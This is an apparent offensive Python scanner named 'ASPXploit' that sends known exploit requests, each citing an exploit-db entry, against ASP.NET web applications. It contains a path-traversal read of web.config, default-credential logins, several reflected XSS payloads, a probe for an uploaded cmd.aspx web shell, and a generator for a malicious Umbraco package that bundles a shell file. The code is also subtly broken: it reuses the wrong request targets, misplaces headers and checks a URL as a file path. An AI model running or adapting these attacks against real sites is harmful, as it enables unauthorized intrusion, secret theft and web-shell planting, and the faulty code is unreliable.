import requests
import random
import string
import zipfile
import os


##inurl:".aspx"



url = "https://www.example.com/"

print("ASPXploit")

useragents = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36"

##random.choice("user-agents.txt")


headers = {
        'Host': url,
        'User-Agent': useragents,
    }
target = url + "Checkbox/Upload.ashx?f=..\..\web.config&n=web.config"
response = requests.get(target, headers)
print(target)
print(response)
print(response.status_code)
print(response.headers)
print(response.text)

target2 = url + "Checkbox/ViewContent.aspx?contentId=1"
response2 = requests.get(target, headers)
print(target2)
print(response2)
print(response2.status_code)
print(response2.headers)
print(response2.text)

target3 = url + "Login.aspx?ReturnUrl=" + url


response3 = requests.get(target, headers)
print(target3)
print(response3)
print(response3.status_code)
print(response3.headers)
print(response3.text)

print("https://www.exploit-db.com/exploits/41086")

target4 = url + "/microixcloud/"
headers2 = {
    'Host': url,
    'User-Agent': useragents,
    'Cache-Control': 'no-cache',
    'Content-Type': 'application/x-www-form-urlencoded',
    "__VIEWSTATE=": "&ctl00%24ctl00%24ASPxCallbackPanel1Root%24ASPxSplitter1%24Content%24ASPxSplitter2%24Content2%24ASPxRoundPanel1%24ASPxCallbackPanel1%24txtUserIDOrBadgeID=1&ctl00%24ctl00%24ASPxCallbackPanel1Root%24ASPxSplitter1%24Content%24ASPxSplitter2%24Content2%24ASPxRoundPanel1%24ASPxCallbackPanel1%24txtPassword=asdsadsad&__CALLBACKID=ctl00%24ctl00%24ASPxCallbackPanel1Root%24ASPxSplitter1%24Content%24ASPxSplitter2%24Content2%24ASPxRoundPanel1%24ASPxCallbackPanel1&__CALLBACKPARAM=c0%3ALogin",    

}

response4 = requests.post(target4, headers2)
print(target4)
print(response4)
print(response4.status_code)
print(response4.headers)
print(response4.text)

print("https://www.exploit-db.com/exploits/40407")

target5 = url + "Default.aspx?tabId=275"

response5 = requests.get(target5, headers)
print(target5)
print(response5)
print(response5.status_code)
print(response5.headers)
print(response5.text)

print("https://www.exploit-db.com/exploits/41985")

target6 = url + "FileExplorer/Explorer.aspx?id=/Uploads"


target7 = url + "host/Uploads/Documents/cmd.aspx"


response6 = requests.get(target6, headers)
print(target6)
print(response6)
print(response6.status_code)
print(response6.headers)
print(response6.text)

response7 = requests.get(target7, headers)
print(target7)
print(response7)
print(response7.status_code)
print(response7.headers)
print(response7.text)

print("https://www.exploit-db.com/exploits/42184")

target8 = url + "details.aspx?id=1"

response8 = requests.get(target8, headers)
print(target8)
print(response8)
print(response8.status_code)
print(response8.headers)
print(response8.text)

print("https://www.exploit-db.com/exploits/42687")

target9 = url + "/secupload2/upload.aspx"

headers3 = {  'Host': url,
            'User-Agent': useragents,
                 'Content-Type': 'multipart/form-data; boundary=--------822119548',
                 'Content-Length': 309
                 
                }
response9 = requests.get(target9, headers3)
print(target9)
print(response9)
print(response9.status_code)
print(response9.headers)
print(response9.text)

print("https://www.exploit-db.com/exploits/44285")

target10 = url + "MasterCalendar/RssFeeds.aspx?Name=abc<script>alert('XSS')</script>xyz"
response10 = requests.get(target10, headers)
print(target10)
print(response10)
print(response10.status_code)
print(response10.headers)
print(response10.text)

print("https://www.exploit-db.com/exploits/44831")

target11 = url + 'myadrenalin/flexiportal/GeneralInfo.aspx?strAction=Update11170%22%3balert(%22HRMS%22)%2f%2f155'

response11 = requests.get(target11, headers)
print(target11)
print(response11)
print(response11.status_code)
print(response11.headers)
print(response11.text)

print("https://www.exploit-db.com/exploits/47611")

target12 = "myadrenalin/AppMaint/ApplicationtEmployeeSearch.aspx?popToken=emp&prntFrmName=AppAccFrm76096%22%3balert(1)%2f%2f150&prntDDLCntrlName=hdnEmpSearch&HRShow=0&CntrlType=txt&Applicationid=&Grade=undefined"
target13 = "Adrenalin/AppMaint/ApplicationtEmployeeSearch.aspx?popToken=emp&prntFrmName=AppAccFrm76096%22%3balert(1)%2f%2f150&prntDDLCntrlName=hdnEmpSearch&HRShow=0&CntrlType=txt&Applicationid=&Grade=undefined"

response12 = requests.get(target12, headers)
print(target12)
print(response12)
print(response12.status_code)
print(response12.headers)
print(response12.text)

response13 = requests.get(target13, headers)
print(target13)
print(response13)
print(response13.status_code)
print(response13.headers)
print(response13.text)


print("https://www.exploit-db.com/exploits/47613")

target14 = url + 'myadrenalin/RPT/SSRSDynamicEditReports.aspx?ReportId=109LWFREPORT.RDL15822%27%3balert(%22Reflected%20XSS%22)%2f%2f773&Export=0'

response14 = requests.get(target14, headers)
print(target14)
print(response14)
print(response14.status_code)
print(response14.headers)
print(response14.text)

print("https://www.exploit-db.com/exploits/47643")

target15 = url + "/eFORCECommand/Account/Login.aspx"


headers4 = {
'ctl00$MainContent$UserName': 'eforce',
'ctl00$MainContent$Password': '123456',
'ctl00$MainContent$btnLogin.x': 20,
'ctl00$MainContent$btnLogin.y': 7
}

response15 = requests.get(target15, headers4)
print(target15)
print(response15)
print(response15.status_code)
print(response15.headers)
print(response15.text)

print("https://www.exploit-db.com/exploits/50164")



target16 = url + "Management/Chat/frmChatSearch.aspx"

response16 = requests.get(target16, headers)
print(target16)
print(response16)
print(response16.status_code)
print(response16.headers)
print(response16.text)


print("https://www.exploit-db.com/exploits/50328")



target17 = url + "Nyron/Library/Catalog/winlibsrch.aspx?skey=C8AF11631DCA40ADA6DE4C2E323B9989&pag=1&tpp=12&sort=4&cap=&pesq=5&thes1=1"


response17 = requests.get(target17, headers)
print(target17)
print(response17)
print(response17.status_code)
print(response17.headers)
print(response17.text)


print("https://www.exploit-db.com/exploits/50674")

package_xml = f"""<?xml version="1.0" encoding="utf-8"?>
<umbPackage>
  <files>
    <file>
      <guid>{{filename}}</guid>
      <orgPath>{{upload_path}}</orgPath>
      <orgName>{{filename}}</orgName>
    </file>
  </files>
  <info>
    <package>
      <name>PoC-{''.join(random.choice(string.ascii_uppercase + string.digits) for _ in range(8))}</name>
      <version>1.0.0</version>
      <iconUrl></iconUrl>
      <license url="http://opensource.org/licenses/MIT">MIT License</license>
      <url>https://example.com</url>
      <requirements>
        <major>0</major>
        <minor>0</minor>
        <patch>0</patch>
      </requirements>
    </package>
    <author>
      <name>CVE-2020-5811</name>
      <website>https://example.com</website>
    </author>
    <contributors>
      <contributor></contributor>
    </contributors>
    <readme><![CDATA[]]></readme>
  </info>
  <DocumentTypes />
  <Templates />
  <Stylesheets />
  <Macros />
  <DictionaryItems />
  <Languages />
  <DataTypes />
  <Actions />
</umbPackage>
"""

##edit the path directory

if not os.path.isfile(url):
  print("[ERROR] please use a correct path for the shell file.")

output_file = "exploit.zip"

package = zipfile.ZipFile(output_file, 'w')
package.writestr('package.xml', package_xml.format(filename=os.path.basename(url), upload_path=url))
package.writestr(os.path.basename(url), open(url, 'r').read())
package.close()

print(f"[DONE] Created Umbraco package: {output_file}")

print("https://www.exploit-db.com/exploits/50241")


target18 = url + "ProcessWait.aspx?POBatch=</script><script>alert(1)</script>&WaitDuration=3"

response18 = requests.get(target18, headers)
print(target18)
print(response18)
print(response18.status_code)
print(response18.headers)
print(response18.text)

print("https://www.exploit-db.com/exploits/51118")
